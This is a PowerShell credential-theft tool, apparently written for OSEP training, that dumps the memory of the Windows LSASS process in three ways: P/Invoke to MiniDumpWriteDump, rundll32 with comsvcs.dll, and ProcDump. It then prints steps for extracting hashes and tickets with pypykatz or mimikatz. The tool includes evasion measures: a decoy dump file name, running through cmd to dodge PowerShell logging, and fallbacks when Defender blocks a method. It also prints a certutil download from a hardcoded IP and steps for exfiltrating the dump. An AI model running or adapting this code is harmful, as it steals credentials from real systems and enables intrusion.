<#
╔══════════════════════════════════════════════════════════════════════════════╗
║          CUSTOM LSASS DUMP — PowerShell Implementation — OSEP                ║
╠══════════════════════════════════════════════════════════════════════════════╣
║                                                                              ║
║  HOW MIMIKATZ sekurlsa::logonpasswords WORKS:                                ║
║  1. Opens a handle to the LSASS process (lsass.exe)                          ║
║  2. Reads LSASS memory which contains cached credentials                     ║
║  3. Parses memory structures to extract NTLM hashes, Kerberos tickets       ║
║  4. Decrypts credentials using keys also stored in LSASS memory             ║
║                                                                              ║
║  OUR APPROACH:                                                               ║
║  We dump LSASS memory to a file, then analyze it offline with mimikatz       ║
║  on Kali (via pypykatz) or on a separate Windows machine.                    ║
║                                                                              ║
║  THREE METHODS:                                                              ║
║  Method 1: MiniDumpWriteDump via P/Invoke (most flexible)                    ║
║  Method 2: comsvcs.dll via rundll32 (one-liner, well-known)                 ║
║  Method 3: ProcDump (SysInternals — Microsoft-signed, legitimate)           ║
║                                                                              ║
║  REQUIRES: Local Administrator or SYSTEM                                     ║
║  NOTE: Defender monitors LSASS access. Use SeDebugPrivilege carefully.       ║
╚══════════════════════════════════════════════════════════════════════════════╝
#>

# ============================================================
# METHOD 1: MiniDumpWriteDump via .NET P/Invoke
# ============================================================
# This is the cleanest method — calls the Windows API directly.
# MiniDumpWriteDump creates a minidump of any process.
# We target lsass.exe.
#
# HOW MiniDumpWriteDump WORKS:
# 1. OpenProcess() — get a handle to lsass.exe with PROCESS_ALL_ACCESS
# 2. Create an output file to write the dump
# 3. MiniDumpWriteDump() — writes the process memory to our file
# 4. Close handles, transfer file to Kali for analysis

function Invoke-LsassDump {
    param(
        [String]$OutputPath = "C:\Windows\Tasks\debug.dmp",  # Innocuous name
        [ValidateSet("MiniDump", "Comsvcs", "ProcDump")]
        [String]$Method = "MiniDump"
    )
    
    Write-Host ""
    Write-Host "╔══════════════════════════════════════╗" -ForegroundColor Cyan
    Write-Host "║     Custom LSASS Dump — OSEP Toolkit  ║" -ForegroundColor Cyan
    Write-Host "╚══════════════════════════════════════╝" -ForegroundColor Cyan
    Write-Host ""
    
    # Check admin
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    if (-not $isAdmin) {
        Write-Host "[-] LSASS dump requires admin privileges" -ForegroundColor Red
        return
    }
    
    switch ($Method) {
        "MiniDump" { Invoke-MiniDumpMethod -OutputPath $OutputPath }
        "Comsvcs"  { Invoke-ComsvcsDump -OutputPath $OutputPath }
        "ProcDump" { Invoke-ProcDumpMethod -OutputPath $OutputPath }
    }
}

# ============================================================
# METHOD 1: MiniDumpWriteDump (Primary — Custom P/Invoke)
# ============================================================

function Invoke-MiniDumpMethod {
    param([String]$OutputPath)
    
    Write-Host "[*] Method: MiniDumpWriteDump via P/Invoke" -ForegroundColor Cyan
    
    # Define Win32 API functions using Add-Type
    # NOTE: Add-Type writes to disk — if Defender blocks this,
    # use Method 2 (comsvcs.dll) instead
    $apiDef = @"
using System;
using System.Runtime.InteropServices;
using System.IO;
using System.Diagnostics;

public class MiniDumper
{
    // MiniDumpWriteDump from dbghelp.dll
    [DllImport("dbghelp.dll", SetLastError = true)]
    public static extern bool MiniDumpWriteDump(
        IntPtr hProcess,
        uint ProcessId,
        IntPtr hFile,
        uint DumpType,
        IntPtr ExceptionParam,
        IntPtr UserStreamParam,
        IntPtr CallbackParam);

    // OpenProcess from kernel32.dll
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern IntPtr OpenProcess(
        uint dwDesiredAccess,
        bool bInheritHandle,
        int dwProcessId);

    [DllImport("kernel32.dll")]
    public static extern bool CloseHandle(IntPtr hObject);

    // Constants
    public const uint PROCESS_ALL_ACCESS = 0x001F0FFF;
    public const uint MiniDumpWithFullMemory = 0x00000002;

    public static bool DumpLsass(string outputPath)
    {
        // Find lsass.exe process
        Process[] procs = Process.GetProcessesByName("lsass");
        if (procs.Length == 0) return false;

        int pid = procs[0].Id;

        // Open handle to LSASS
        IntPtr hProcess = OpenProcess(PROCESS_ALL_ACCESS, false, pid);
        if (hProcess == IntPtr.Zero) return false;

        // Create output file
        FileStream fs = new FileStream(outputPath, FileMode.Create);

        // Write the minidump
        bool result = MiniDumpWriteDump(
            hProcess,
            (uint)pid,
            fs.SafeFileHandle.DangerousGetHandle(),
            MiniDumpWithFullMemory,  // Full memory dump
            IntPtr.Zero,
            IntPtr.Zero,
            IntPtr.Zero);

        fs.Close();
        CloseHandle(hProcess);

        return result;
    }
}
"@
    
    try {
        Add-Type -TypeDefinition $apiDef -Language CSharp
        
        Write-Host "[*] Dumping LSASS to $OutputPath..." -ForegroundColor Yellow
        $result = [MiniDumper]::DumpLsass($OutputPath)
        
        if ($result) {
            $size = (Get-Item $OutputPath).Length
            $sizeMB = [math]::Round($size / 1MB, 2)
            Write-Host "[+] LSASS dump successful: $OutputPath ($sizeMB MB)" -ForegroundColor Green
            Show-ExtractionInstructions $OutputPath
        } else {
            Write-Host "[-] MiniDumpWriteDump failed. Error: $([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())" -ForegroundColor Red
            Write-Host "[!] Try Method 2 (comsvcs.dll) or run as SYSTEM" -ForegroundColor Yellow
        }
    } catch {
        Write-Host "[-] Add-Type failed (Defender may have blocked it): $_" -ForegroundColor Red
        Write-Host "[!] Falling back to comsvcs.dll method..." -ForegroundColor Yellow
        Invoke-ComsvcsDump -OutputPath $OutputPath
    }
}

# ============================================================
# METHOD 2: comsvcs.dll (One-liner, No Add-Type needed)
# ============================================================
# comsvcs.dll is a legitimate Windows DLL that has an exported
# function called MiniDump. We can call it via rundll32.
# This avoids Add-Type and P/Invoke entirely.
#
# The function signature is:
#   MiniDump(PID, OutputFile, FullDump)

function Invoke-ComsvcsDump {
    param([String]$OutputPath)
    
    Write-Host "[*] Method: comsvcs.dll via rundll32" -ForegroundColor Cyan
    
    # Find LSASS PID
    $lsassPid = (Get-Process lsass).Id
    Write-Host "[*] LSASS PID: $lsassPid" -ForegroundColor Gray
    
    # Call rundll32 with comsvcs.dll MiniDump export
    # Format: rundll32 C:\windows\system32\comsvcs.dll, MiniDump <PID> <outfile> full
    Write-Host "[*] Dumping via comsvcs.dll..." -ForegroundColor Yellow
    
    $cmd = "rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lsassPid $OutputPath full"
    
    try {
        # Run via cmd to avoid PowerShell logging the full command
        cmd /c $cmd 2>&1 | Out-Null
        
        Start-Sleep -Seconds 3  # Give it time to write
        
        if (Test-Path $OutputPath) {
            $size = (Get-Item $OutputPath).Length
            if ($size -gt 1MB) {
                $sizeMB = [math]::Round($size / 1MB, 2)
                Write-Host "[+] LSASS dump successful: $OutputPath ($sizeMB MB)" -ForegroundColor Green
                Show-ExtractionInstructions $OutputPath
            } else {
                Write-Host "[-] Dump file too small ($size bytes) — may have failed" -ForegroundColor Red
            }
        } else {
            Write-Host "[-] Dump file not created. Defender may have blocked it." -ForegroundColor Red
            Write-Host "[!] Try running as SYSTEM (e.g., from a service or PsExec -s)" -ForegroundColor Yellow
        }
    } catch {
        Write-Host "[-] comsvcs.dll method failed: $_" -ForegroundColor Red
    }
}

# ============================================================
# METHOD 3: ProcDump (Microsoft SysInternals)
# ============================================================
# ProcDump is Microsoft-signed — Defender won't block the binary itself.
# Download from: https://docs.microsoft.com/sysinternals/downloads/procdump
# Or transfer from Kali.

function Invoke-ProcDumpMethod {
    param([String]$OutputPath)
    
    Write-Host "[*] Method: ProcDump (SysInternals)" -ForegroundColor Cyan
    
    # Check if procdump is available
    $procdump = $null
    @("procdump.exe", "procdump64.exe", "C:\Windows\Tasks\procdump64.exe", "C:\temp\procdump64.exe") | ForEach-Object {
        if (Test-Path $_ -ErrorAction SilentlyContinue) { $procdump = $_ }
        if (Get-Command $_ -ErrorAction SilentlyContinue) { $procdump = $_ }
    }
    
    if (-not $procdump) {
        Write-Host "[-] procdump64.exe not found" -ForegroundColor Red
        Write-Host "[!] Download: https://docs.microsoft.com/sysinternals/downloads/procdump" -ForegroundColor Yellow
        Write-Host "[!] Or transfer from Kali: python3 -m http.server 80" -ForegroundColor Yellow
        Write-Host "[!] certutil -urlcache -f http://192.168.45.175/procdump64.exe C:\Windows\Tasks\procdump64.exe" -ForegroundColor White
        return
    }
    
    $lsassPid = (Get-Process lsass).Id
    Write-Host "[*] Running: $procdump -accepteula -ma $lsassPid $OutputPath" -ForegroundColor Yellow
    
    & $procdump -accepteula -ma $lsassPid $OutputPath 2>&1
    
    if (Test-Path $OutputPath) {
        $sizeMB = [math]::Round((Get-Item $OutputPath).Length / 1MB, 2)
        Write-Host "[+] Dump created: $OutputPath ($sizeMB MB)" -ForegroundColor Green
        Show-ExtractionInstructions $OutputPath
    }
}

# ============================================================
# POST-DUMP: How to extract credentials
# ============================================================
function Show-ExtractionInstructions {
    param([String]$DumpPath)
    
    Write-Host ""
    Write-Host "╔══════════════════════════════════════════════════════════╗" -ForegroundColor Green
    Write-Host "║  NEXT STEPS — Extract credentials from dump              ║" -ForegroundColor Green
    Write-Host "╠══════════════════════════════════════════════════════════╣" -ForegroundColor Green
    Write-Host "║                                                          ║" -ForegroundColor Green
    Write-Host "║  1. Transfer dump to Kali:                               ║" -ForegroundColor Green
    Write-Host "║     # Host on target:                                    ║" -ForegroundColor Green
    Write-Host "║     python3 -m http.server 8888                          ║" -ForegroundColor Green
    Write-Host "║     # Download on Kali:                                  ║" -ForegroundColor Green
    Write-Host "║     wget http://TARGET:8888/debug.dmp                    ║" -ForegroundColor Green
    Write-Host "║                                                          ║" -ForegroundColor Green
    Write-Host "║  2. Extract with pypykatz (Python mimikatz):             ║" -ForegroundColor Green
    Write-Host "║     pypykatz lsa minidump debug.dmp                      ║" -ForegroundColor Green
    Write-Host "║                                                          ║" -ForegroundColor Green
    Write-Host "║  3. Or with mimikatz on Windows:                         ║" -ForegroundColor Green
    Write-Host "║     sekurlsa::minidump debug.dmp                         ║" -ForegroundColor Green
    Write-Host "║     sekurlsa::logonpasswords                             ║" -ForegroundColor Green
    Write-Host "║                                                          ║" -ForegroundColor Green
    Write-Host "║  4. Install pypykatz:                                    ║" -ForegroundColor Green
    Write-Host "║     pip3 install pypykatz --break-system-packages        ║" -ForegroundColor Green
    Write-Host "║                                                          ║" -ForegroundColor Green
    Write-Host "╚══════════════════════════════════════════════════════════╝" -ForegroundColor Green
}

Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║          Custom LSASS Dump — Loaded Successfully             ║
╠══════════════════════════════════════════════════════════════╣
║  Usage:                                                      ║
║    Invoke-LsassDump                         (MiniDump)       ║
║    Invoke-LsassDump -Method Comsvcs         (comsvcs.dll)    ║
║    Invoke-LsassDump -Method ProcDump        (SysInternals)   ║
║    Invoke-LsassDump -OutputPath "C:\temp\d.dmp"              ║
║                                                              ║
║  Then on Kali: pypykatz lsa minidump debug.dmp               ║
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Cyan
